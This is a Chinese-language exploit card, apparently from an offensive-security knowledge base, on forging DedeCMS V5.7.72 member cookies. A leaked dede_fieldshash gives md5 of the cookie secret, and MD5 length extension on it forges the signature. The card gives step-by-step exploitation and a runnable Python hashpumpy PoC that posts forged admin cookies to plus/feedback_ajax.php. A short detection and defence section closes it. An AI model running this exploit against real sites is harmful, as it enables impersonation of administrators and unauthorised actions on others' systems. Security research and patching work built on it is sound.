---
id: web-generic-auth-cookie-dedecms-fieldshash-md5-length-extension-cookie-forge
title: DedeCMS dede_fieldshash 泄露 md5(cfg_cookie_encode)：MD5 长度扩展伪造 DedeUserID Cookie，plus/ 入口绕过 XSSClean 空字节过滤实现任意用户越权
type: scenario
domain: web
path: web/generic/auth/cookie
technique: dedecms-fieldshash-md5-length-extension-cookie-forge
tags:
- dedecms
- php
- cookie
- md5
- length-extension
- signature-forgery
- auth-bypass
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: DedeCMS V5.7.72 正式版 20180109（原文标注为最新版）
verification:
  verified_by: verifier-V1452
  verified_at: '2026-12-21T03:32:54+08:00'
  notes: 已对照原文与 12 张图核对：GetCookie 前16位比较、PrintAutoFieldsAdd 的 dede_fieldshash=md5(dede_addonfields.cfg_cookie_encode)、rand(28,32)、GetNum 去非数字、XSSClean 删控制字符、plus/feedback_ajax.php 伪造 Cookie 越权评论与图文一致；affected_versions 原文『漏洞影响：V5.7.72 正式版20180109 (最新版)』明确，保留；PoC 为原文手写 MD5 续算的 hashpumpy 等价重写（卡内已注明），截图实测值 18a2c0d02ce7ea6d 一致。
url: /docs/web/generic/auth/cookie/web-generic-auth-cookie-dedecms-fieldshash-md5-length-extension-cookie-forge/
draft: false
kb_aliases:
- DedeCMS 哈希长度扩展越权
- dede_fieldshash 泄露 md5(cfg_cookie_encode)
- DedeUserID 长度扩展伪造
- DedeUserID__ckMd5 长度扩展
- cfg_cookie_encode 长度 28-32 枚举
- plus feedback_ajax 越权评论
- hash length extension cookie forge
---

## 一句话结论

DedeCMS 会员认证 Cookie 的签名是 `substr(md5($cfg_cookie_encode . $_COOKIE['DedeUserID']), 0, 16)`，属于 secret 前缀 MD5；默认未配置自定义字段时，会员"添加文章"页输出的隐藏域 `dede_fieldshash` 恰好等于 `md5($cfg_cookie_encode)`，泄露了密钥摘要；而安装时 `$cfg_cookie_encode` 由 `rand(28,32)` 生成（长度只有 5 种可能）。对泄露摘要做 MD5 长度扩展并追加目标 userid，即可伪造 `DedeUserID`（值 = MD5 padding 字节 + userid）及配套 `DedeUserID__ckMd5`；由于会员侧入口的 XSSClean 会删掉 padding 里的空字节，实际要打 `plus/` 下不经过 config.php 的入口（如 `plus/feedback_ajax.php`），原文以伪造 admin 身份成功越权发表文章评论验证。

## 原理

- **签名结构**：`GetCookie($key)` 要求 `$_COOKIE[$key.'__ckMd5'] == substr(md5($cfg_cookie_encode . $_COOKIE[$key]), 0, 16)` 才返回 Cookie 值，否则返回空串；会员身份取 `$this->M_ID = $this->GetNum(GetCookie("DedeUserID"))`。签名是 `md5(secret || 用户可控值)` 的 secret-prefix 构造，且只比较摘要前 16 个 hex 字符；MD5 是 Merkle–Damgård 结构，已知 `md5(secret)` 与 secret 长度就能从该摘要状态续压任意后缀，得到 `md5(secret || padding || 后缀)`——长度扩展。
- **密钥摘要从哪里来**：会员"添加文章"页 `/member/article_add.php`（dopost 为空的分支）包含模板 `member/templets/article_add.htm`，模板调用 `PrintAutoFieldsAdd()`；该函数输出两个隐藏域：`dede_addonfields` 与 `dede_fieldshash = md5($dede_addonfields . $cfg_cookie_encode)`。默认情况下站点没有为文章配置自定义字段，`$dede_addonfields` 为空串，于是 `dede_fieldshash = md5($cfg_cookie_encode)`——正好是长度扩展所需的 32 位 hex 摘要（若 addonfields 非空，摘要变成 md5(data||secret)，secret 不在前缀，本手法不成立）。
- **密钥长度可枚举**：安装流程 step3 中 `$length = rand(28,32);` 生成 `$cfg_cookie_encode`，长度只可能是 28-32 字节。长度扩展必须按 `len(secret)` 生成 padding，因此对 5 种长度各构造一个候选 `DedeUserID`（原文 POC 正是循环 28..32 输出 5 个候选值）。
- **长度扩展构造**：把 `dede_fieldshash` 的 32 位 hex 每 8 位按小端翻转还原成 4 个 32-bit 状态（A、B、C、D），从该状态续压「第二块」：对候选长度 L，伪造 Cookie 值 = `MD5_pad(L) || userid`（`MD5_pad(L) = 0x80 + 若干 0x00 + 8 字节小端比特长度`，比特长度 = L×8），续压块为 `userid + MD5_pad_final(64 + len(userid))`；结果即 `md5(cfg_cookie_encode || MD5_pad(L) || userid)`，取其前 16 位 hex 作为 `DedeUserID__ckMd5`。5 个候选长度只是第一块 padding 里长度字段不同（28-31 仅差 1 个字节），续压块相同，因此一个 `DedeUserID__ckMd5` 配 5 个候选 `DedeUserID`，逐个尝试即可。
- **为什么末尾追加的 userid 能被认成目标用户**：`GetNum()` 实现为 `preg_replace("/[^0-9\.]/", '', $fnum)`，把 padding 里的非数字字节（0x80、0x00、长度字节）全部剥掉，只剩末尾的 userid 数字，`M_ID` 因此等于被冒充的用户 id。
- **XSSClean 过滤与入口差异**：会员侧全局 config.php 会对输入（含 `$_COOKIE`）调用 `XSSClean()`，其核心是 `$val = preg_replace('/[\x00-\x08,\x0b-\x0c,\x0e-\x19]/', '', $val);`——padding 里的 0x00 等控制字符被删掉，Cookie 值被改动，长度扩展校验必然失败。但 `plus/` 目录下的脚本直接包含 `common.inc.php` 而不是 `config.php`，不经过这步过滤，padding 的空字节原样保留；于是改用 `plus/feedback_ajax.php`（文章评论接口）提交伪造 Cookie 即可。
- **越权效果**：携带伪造的 `DedeUserID`/`DedeUserID__ckMd5` 调 `plus/feedback_ajax.php`（`dopost=send&aid=<文章id>&...`），服务端按该身份记录评论作者——原文截图显示评论作者为 admin，页面评论区出现 admin 发表的评论，实现任意会员身份的越权操作。

## 触发条件

- 目标为 DedeCMS V5.7.72 正式版 20180109（原文标注为最新版；具备同款 GetCookie/PrintAutoFieldsAdd 逻辑的实例同样适用）。
- 任意已注册会员可访问会员中心"添加文章"页面，且站点文章模型未配置自定义字段（`$dede_addonfields` 为空），使 `dede_fieldshash = md5($cfg_cookie_encode)`。
- 目标存在 `plus/` 目录下可直接调用的操作入口（如文章评论 `plus/feedback_ajax.php`），且该入口直接包含 common.inc.php、不加载带 XSSClean 的 config.php。
- 目标会员 id 可预测（默认管理员会员 id 通常为 1）；请求能携带 URL 编码的原始控制字节（`%80%00...`）。
- `$cfg_cookie_encode` 长度未知但只可能是 28-32（安装时 rand(28,32)），可逐候选尝试。

## 利用步骤

1. 注册/登录一个普通会员，访问 `/member/article_add.php`，查看页面源码，取得隐藏域 `dede_fieldshash` 的值（= md5($cfg_cookie_encode)）并确认同一表单的 `dede_addonfields` 为空。
2. 确定要冒充的 `DedeUserID`（管理员会员通常为 1）。
3. 对 L=28..32 五个候选长度，构造 `DedeUserID` Cookie 值 = `MD5_pad(L) + userid` 的 URL 编码（`%80%00...%00` 后接 userid）。
4. 以 `dede_fieldshash` 为已知摘要做 MD5 长度扩展（原文 POC 手写 MD5 压缩函数续算；等价工具 hashpump/hash_extender 的参数为：原摘要 = dede_fieldshash、原消息 = 空串、追加 = userid、密钥长度 = L），取扩展后完整摘要前 16 位 hex 作为 `DedeUserID__ckMd5`。5 个候选长度共用同一个续接块与同一个签名。
5. 依次用 5 个候选 `DedeUserID` + 该 `DedeUserID__ckMd5` 向 `plus/` 入口发请求（原文：`POST /plus/feedback_ajax.php`，`dopost=send&aid=<文章id>&fid=0&face=6&feedbacktype=feedback&validate=abcd&notuser=&username=&pwd=&msg=<内容>`），哪一个被接受即命中真实密钥长度。
6. 响应/评论列表出现目标用户（admin）名义的评论即越权成功；不要走 member/ 下的页面提交，XSSClean 会把 `%00` 删掉导致失败。

## PoC

原文 POC（Python 2）核心是手写 MD5 续算：从 `dede_fieldshash` 取 A/B/C/D 四段小端状态，对「userid + 末尾 padding」这一块继续压缩，输出 5 个候选 DedeUserID 与 1 个 DedeUserID__ckMd5。等价的最小化写法（hashpumpy）：

```python
# pip install hashpumpy requests
from hashpumpy import hashpump
import urllib.parse, requests

leak   = '8b5d1a6dd0899aff8658b667a0923765'  # /member/article_add.php 页面中 dede_fieldshash 的值
userid = '1'                                  # 要冒充的 DedeUserID（管理员会员通常为 1）
base   = 'http://target/plus/feedback_ajax.php'

for L in range(28, 33):                       # $cfg_cookie_encode 长度：安装时 rand(28,32)
    new_hash, new_msg = hashpump(leak, '', userid, L)      # 依次为原摘要、原消息(空)、追加内容、密钥长度
    cookies = {
        'DedeUserID': urllib.parse.quote(new_msg),         # MD5_pad(L) + userid（%80%00... 原始字节）
        'DedeUserID__ckMd5': new_hash[:16],                # GetCookie 只比较前 16 位 hex
    }
    r = requests.post(base, cookies=cookies, data={
        'dopost': 'send', 'aid': '1', 'fid': '0', 'face': '6',
        'feedbacktype': 'feedback', 'validate': 'abcd',
        'notuser': '', 'username': '', 'pwd': '', 'msg': 'test123'})
    if 'test123' in r.text:                   # 评论提交成功：已以目标用户身份越权
        print('hit L =', L, cookies); break
```

原文实测（截图）：伪造 `DedeUserID=%80%00...%00...` 与 `DedeUserID__ckMd5=18a2c0d02ce7ea6d` 后 POST `plus/feedback_ajax.php`，响应 HTML 中评论作者为 `member/index.php?uid=admin` 的 admin，评论区出现 admin 发表的评论。

## 变体与关联

- **关联（同 CMS 同 Cookie）**：[[web-generic-auth-cookie-dedecms-member-index-uid-md5-oracle]] 用 `member/index.php?uid=` 的 last_vid 签名 oracle 拿到同一签名，是"不泄露摘要、只要 oracle"的路线；本卡是"泄露 md5(secret) + 长度扩展"的路线，两者都伪造 `DedeUserID__ckMd5`，但泄露源、入口与构造完全不同。组合接管后台见 [[web-generic-auth-dedecms-frontend-cookie-reset-admin-password-chain]]。
- **关联（长度扩展手法）**：[[crypto-hash-md5-length-extension-password-forge-admin]]（md5(secret||password) 密码哈希伪造）、[[crypto-hash-md5-length-extension-action-signature-oracle]]（md5(secret+param+action) 接口签名追加）、[[crypto-hash-sha256-length-extension-append-field]]（SHA256 变体）。
- **变体**：`GetCookie($key)` 对任意 cookie 名都用同一 `md5(cfg_cookie_encode . value)` 校验，同一泄露可用于伪造其它经 GetCookie 校验的 Cookie（如 last_vid、DedeLoginTime 等）。任何把 `md5(x . $cfg_cookie_encode)` 这类含密钥摘要的隐藏域输出到前端（且 x 为空）的位置都可作为泄露源；手写续算可换 hashpump / hashpumpy / hash_extender。
- **边界**：站点配置了自定义字段使 `$dede_addonfields` 非空后，`dede_fieldshash = md5(addonfields . cfg_cookie_encode)`，secret 不在前缀，长度扩展不适用；没有 `plus/` 这类绕过 XSSClean 的入口（全部入口经 config.php 过滤）时 padding 空字节被清掉，攻击失败；改用 HMAC 签名或已加固的版本不可用。

## 检测与防御

- **检测**：Cookie 中出现大量 `%00`/`%80` 等原始控制字节（尤其 `DedeUserID` 值含非数字字节）；`DedeUserID` 值不是纯数字却被服务端受理；同一来源对 `plus/` 评论接口短时间内尝试 5 个相似 Cookie（候选长度枚举）；评论作者与登录会话、IP 不一致；`dede_fieldshash` 被复制进 Cookie 的关联迹象。
- **防御**：升级到修复版本；Cookie 签名改用 HMAC（`hash_hmac('md5', $value, $cfg_cookie_encode)`，不受长度扩展影响）或随机盐绑定；不要把 `md5($dede_addonfields.$cfg_cookie_encode)` 这类含密钥摘要的值输出到前端；所有入口统一对输入做规范化过滤（不要因入口不同而漏过滤），并要求 `DedeUserID` 这类 Cookie 必须为纯数字/白名单格式；WAF 拦截 Cookie 中的控制字符。
